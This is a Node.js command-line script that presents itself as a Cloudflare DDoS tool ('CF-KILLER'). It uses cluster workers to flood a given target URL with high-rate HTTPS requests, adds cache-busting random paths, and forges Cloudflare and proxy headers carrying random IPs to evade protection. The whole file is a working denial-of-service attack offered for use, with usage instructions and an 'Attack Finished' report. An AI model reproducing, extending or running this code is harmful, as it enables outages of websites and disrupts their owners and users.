#!/usr/bin/env node
const cluster = require('cluster');
const os = require('os');
const http2 = require('http2');
const https = require('https');
const tls = require('tls');
const crypto = require('crypto');
const fs = require('fs');

// ========== CONFIG ==========
process.setMaxListeners(0);
process.env.UV_THREADPOOL_SIZE = os.cpus().length * 8;

const args = process.argv.slice(2);
const targetUrl = args[0];
const timeSec = parseInt(args[1]);
const targetRps = parseInt(args[2]);
const threads = parseInt(args[3]);
const proxyFile = args[4];

if (!targetUrl || !timeSec || !targetRps || !threads) {
    console.log(`
\x1b[31m[Cloudflare DDoS Tool \x1b[0m
Usage: node ddos.js <url> <time> <rps> <threads> <proxy.txt>

Example: node ddos.js https://target.com 60 50000 5000 proxies.txt
    `);
    process.exit(1);
}

const parsedUrl = new URL(targetUrl);
const targetHost = parsedUrl.hostname;
const targetPort = parsedUrl.port || (parsedUrl.protocol === 'https:' ? 443 : 80);
const endTime = Date.now() + (timeSec * 1000);
const cores = os.cpus().length;
const workers = Math.min(cores, 16);
const rpsPerWorker = Math.floor(targetRps / workers);
const threadsPerWorker = Math.floor(threads / workers);

console.log(`\x1b[31m[CF-KILLER] 50k+ RPS Cloudflare DDoS\x1b[0m`);
console.log(`Target: ${targetUrl}`);
console.log(`Duration: ${timeSec}s | Target RPS: ${targetRps}`);
console.log(`Workers: ${workers} | RPS/Worker: ${rpsPerWorker}`);
console.log(`Threads/Worker: ${threadsPerWorker}\n`);

// ========== LOAD PROXIES ==========
let proxies = [];
if (proxyFile && fs.existsSync(proxyFile)) {
    proxies = fs.readFileSync(proxyFile, 'utf8')
        .split('\n')
        .filter(p => p.trim() && !p.startsWith('#'));
    console.log(`[+] Loaded ${proxies.length} proxies\n`);
}

// ========== CLOUDFLARE BYPASS HEADERS ==========
const userAgents = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/121.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
];

function randomString(len) {
    return crypto.randomBytes(Math.ceil(len/2)).toString('hex').slice(0, len);
}

function randomIP() {
    return `${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}`;
}

function generateHeaders() {
    return {
        ':method': 'GET',
        ':path': '/?' + randomString(16) + '=' + randomString(16) + '&t=' + Date.now(),
        ':scheme': 'https',
        ':authority': targetHost,
        'user-agent': userAgents[Math.floor(Math.random() * userAgents.length)],
        'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
        'accept-language': 'en-US,en;q=0.9',
        'accept-encoding': 'gzip, deflate, br',
        'cache-control': 'no-cache, no-store, must-revalidate',
        'pragma': 'no-cache',
        'cf-connecting-ip': randomIP(),
        'cf-ray': randomString(16) + '-' + ['LHR','CDG','FRA','SIN'][Math.floor(Math.random()*4)],
        'x-forwarded-for': randomIP(),
        'x-real-ip': randomIP(),
        'true-client-ip': randomIP(),
        'upgrade-insecure-requests': '1'
    };
}

// ========== TLS CONFIG ==========
const tlsCiphers = [
    'TLS_AES_256_GCM_SHA384',
    'TLS_CHACHA20_POLY1305_SHA256',
    'TLS_AES_128_GCM_SHA256',
    'ECDHE-ECDSA-AES128-GCM-SHA256',
    'ECDHE-RSA-AES128-GCM-SHA256'
].join(':');

const secureOptions = crypto.constants.SSL_OP_NO_SSLv2 | crypto.constants.SSL_OP_NO_SSLv3 | 
                      crypto.constants.SSL_OP_NO_TLSv1 | crypto.constants.SSL_OP_NO_TLSv1_1;

// ========== WORKER PROCESS ==========
if (cluster.isPrimary) {
    for (let i = 0; i < workers; i++) {
        cluster.fork();
    }
    
    let totalReqs = 0;
    const startTime = Date.now();
    
    cluster.on('message', (worker, msg) => {
        if (msg.type === 'stats') {
            totalReqs += msg.count;
            const elapsed = (Date.now() - startTime) / 1000;
            const currentRps = Math.round(totalReqs / elapsed);
            process.stdout.write(`\r\x1b[36m[RPS: ${currentRps}] Total: ${totalReqs} reqs\x1b[0m`);
        }
    });
    
    setTimeout(() => {
        console.log(`\n\n\x1b[32m[+] Attack Finished!\x1b[0m`);
        console.log(`\x1b[32m[+] Total Requests: ${totalReqs}\x1b[0m`);
        console.log(`\x1b[33m[+] Average RPS: ${Math.round(totalReqs / timeSec)}\x1b[0m`);
        process.exit(0);
    }, timeSec * 1000);
    
} else {
    // Worker process
    let requestCount = 0;
    let lastReport = Date.now();
    const agent = new https.Agent({
        keepAlive: true,
        keepAliveMsecs: 60000,
        maxSockets: Infinity,
        maxFreeSockets: 256
    });
    
    function sendRequest() {
        return new Promise((resolve) => {
            const path = '/?' + randomString(16) + '=' + randomString(16) + '&_=' + Date.now();
            const options = {
                hostname: targetHost,
                port: targetPort,
                path: path,
                method: 'GET',
                headers: generateHeaders(),
                agent: agent,
                rejectUnauthorized: false,
                timeout: 3000
            };
            
            const req = https.request(options, (res) => {
                res.resume();
                resolve();
            });
            req.on('error', () => resolve());
            req.on('timeout', () => { req.destroy(); resolve(); });
            req.end();
        });
    }
    
    async function sendBatch(batchSize) {
        const promises = [];
        for (let i = 0; i < batchSize; i++) {
            promises.push(sendRequest());
        }
        await Promise.all(promises);
    }
    
    async function attackLoop() {
        if (Date.now() >= endTime) {
            process.exit(0);
        }
        
        const batchSize = Math.max(1, Math.min(100, Math.floor(rpsPerWorker / 10)));
        const startBatch = Date.now();
        
        await sendBatch(batchSize);
        requestCount += batchSize;
        
        if (Date.now() - lastReport >= 1000) {
            process.send({ type: 'stats', count: requestCount });
            requestCount = 0;
            lastReport = Date.now();
        }
        
        const elapsed = Date.now() - startBatch;
        const expectedDelay = (batchSize / rpsPerWorker) * 1000;
        const delay = Math.max(0, expectedDelay - elapsed);
        
        setTimeout(attackLoop, delay);
    }
    
    for (let i = 0; i < threadsPerWorker; i++) {
        setTimeout(attackLoop, i * 10);
    }
}